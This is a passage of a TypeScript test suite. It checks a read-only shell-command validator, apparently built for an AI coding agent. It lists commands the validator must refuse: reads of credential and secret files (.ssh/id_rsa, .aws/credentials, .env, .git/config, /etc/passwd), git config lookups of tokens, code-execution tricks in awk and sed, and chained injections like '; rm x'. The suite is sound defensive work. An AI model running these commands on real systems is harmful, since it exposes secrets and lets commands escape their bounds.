    "rg foo ../x",
    "rg foo src/../../x",
    "rg --files /",
    "rg -e foo /etc",
    "rg -a foo /proc",
    "rg --glob '*.ts' foo /etc",
    "rg --ignore-file=/etc/x foo",
    "rg -f/etc/x foo",
    "echo x | rg . /",
    // A command that runs a program or a script of the caller's choosing is not on the allow list.
    "awk '{print}' f",
    "awk 'BEGIN{system(\"id\")}'",
    "awk -f prog.awk f",
    "sed -n 1p f",
    "sed 's/a/b/e' f",
    "sed -n '1w out' f",
    "sed -e 'e id' f",
    "perl -e 'print 1'",
    "python -c 'print(1)'",
    "python3 -c 'print(1)'",
    "node -e 'console.log(1)'",
    "ruby -e 'puts 1'",
    "cat f | awk '{print}'",
    "cat f | sed s/a/b/",
  ])("#478/AC-2 refuses %j", (command) => {
    expect(isReadOnlyShellCommand(command)).toBe(false);
  });

  it.each([
    // grep is not the recursive tool: every spelling of recursion is refused, rg is.
    "grep -r foo src",
    "grep -r foo",
    "grep -rn foo src",
    "grep -nr foo src",
    "grep -iR foo src",
    "grep -rn 'a b' src | tail -n 5",
    "grep --recursive foo src",
    "grep --include='*.ts' -r foo src",
    "grep -d recurse foo src",
    "grep --directories=recurse foo src",
    "grep --dereference-recursive foo src",
    // rg stays inside what it skips by default: no hidden, no ignored files.
    "rg --hidden foo",
    "rg --hidden foo src",
    "rg -u foo",
    "rg -uu foo",
    "rg -uuu foo",
    "rg -nuu foo",
    "rg --unrestricted foo",
    "rg --no-ignore foo",
    "rg --no-ignore-vcs foo",
    "rg --no-ignore-dot foo",
    "rg --no-ignore-parent foo",
    "rg --no-ignore-global foo",
    "rg -. foo",
    "rg -n. foo",
    // A positive glob is a whitelist and brings hidden and ignored files back.
    "rg -g .env foo",
    "rg -g '*' foo",
    "rg -g '*.ts' foo",
    "rg --glob=.env foo",
    "rg --glob '**/.aws/*' foo",
    "rg --iglob '*' foo",
    "rg -g '!x' -g '*' foo",
    // `.git/config` can hold a token in a remote URL, and an explicit path is searched hidden or not.
    "cat .git/config",
    "cat ./.git/config",
    "head .git/config",
    "grep url .git/config",
    "rg url .git/config",
    "rg url .git",
    "ls .git",
    // Outside a git repository rg applies no ignore file, so a directory there is searched whole.
    "rg foo ~/Workspace/proj",
    "rg foo ~/Workspace",
    "rg --files ~/Workspace/proj",
    "rg foo ~/.ahrena-code/userdata/logs",
  ])("#478/AC-2 refuses the recursive search %j", (command) => {
    expect(isReadOnlyShellCommand(command, options)).toBe(false);
  });

  it.each([
    // The directory git is pointed at obeys the read roots and the secret names.
    "git -C ~ show HEAD:.aws/credentials",
    "git -C ~ log",
    "git -C /etc log -p",
    "git -C /x log --oneline",
    "git -C ../outside log",
    "git -C link log",
    "git -C ~/Workspace/proj/.ssh log",
    "git -C src -C .. log",
    "git -C",
    "git --git-dir=/etc/x log",
    "git --git-dir /etc/x log",
    "git --work-tree=/etc log",
    "git --work-tree /etc log",
    // A revision and path names no secret file.
    "git show HEAD:.env",
    "git show HEAD:src/.env.local",
    "git show HEAD:.aws/credentials",
    "git show :.env",
    "git show HEAD:config/credentials.json",
    "git show HEAD:keys/server.pem",
    "git show HEAD:.ssh/id_rsa",
    "git diff HEAD~1 -- .env",
    "git log -p -- src/secrets.yaml",
    "git ls-files .env",
    "git -C src show HEAD:.env",
    // git config reads only the identity and the remote URLs.
    "git config --get http.https://github.com/.extraheader",
    "git config --get credential.helper",
    "git config --get-regexp http.*",
    "git config --get-regexp .",
    "git config --get-regexp token",
    "git config --get-all http.extraheader",
    "git config --get-all user.name extra",
    "git config --get user.name extra",
    "git config --get remote.origin.pushurl",
    "git config --get remote.origin.url",
    "git config --get-regexp remote.origin.url",
    "git config --get remote.origin",
    "git config --get remote..url",
    "git config --list",
    "git config -l",
    "git config --list --show-origin",
    "git config --get",
    "git config --get --default x user.name",
    "git config --file /etc/x --get user.name",
    "git config --global --get user.name",
    // A git path operand obeys the read roots: git diff compares files anywhere when a path lies
    // outside the repository.
    "git diff /dev/null ~/.config/gh/hosts.yml",
    "git diff -- ../../../../../.config/gh/hosts.yml /dev/null",
    "git diff --no-index /dev/null ~/.ssh/id_ed25519",
    "git diff /dev/null /etc/passwd",
    "git diff -- /etc/passwd /dev/null",
    "git diff HEAD -- ../outside/data.txt",
    "git diff linkfile /dev/null",
    "git log -p -- /etc/passwd",
    "git show ~/.config/gh/hosts.yml",
    "git ls-files -- ../outside",
    // `.git/config` can hold a token in a remote URL.
    "git show HEAD:.git/config",
    "git diff HEAD -- .git/config",
    "git ls-files .git/config",
  ])("#478/AC-2 refuses the git read %j", (command) => {
    expect(isReadOnlyShellCommand(command, options)).toBe(false);
  });

  it.each([[undefined], [null], [42], [["ls"]], [{}]])(
    "#478/AC-2 refuses a command that is not a string: %j",
    (command) => {
      expect(isReadOnlyShellCommand(command)).toBe(false);
    },
  );
});

describe("unwrapShellInvocation", () => {
  it.each([
    ["/bin/zsh -lc 'gh issue list -R o/r'", "gh issue list -R o/r"],
    ["/bin/bash -lc 'ls -la'", "ls -la"],
    ['zsh -c "ls -la"', "ls -la"],
    ["/usr/bin/sh -c 'git status'", "git status"],
    ['/bin/zsh -lc "gh issue list --search "\'`x`\'" -L 3"', "gh issue list --search `x` -L 3"],
  ])("#478/AC-5 unwraps %j", (command, script) => {
    expect(unwrapShellInvocation(command)).toBe(script);
  });

  it.each([
    "/bin/zsh -lc 'ls' extra",
    "/bin/zsh -lc 'ls'; rm x",
    "/bin/zsh -lc 'ls' | sh",
    "/bin/zsh -lc ls",
    "/bin/zsh -lc 'ls",
    "/bin/zsh -x -lc 'ls'",
    "/bin/zsh -l -c 'ls'",
    "/bin/zsh -lc",
    "/bin/zsh -lc ''",
    "./zsh -lc 'ls'",
    "fish -c 'ls'",
    "env zsh -lc 'ls'",
    '/bin/zsh -lc "echo $HOME"',
    '/bin/zsh -lc "echo \\"x\\""',
    "ls",
    "",
    42,
    undefined,
  ])("#478/AC-5 does not unwrap %j", (command) => {
    expect(unwrapShellInvocation(command)).toBeNull();
  });
});
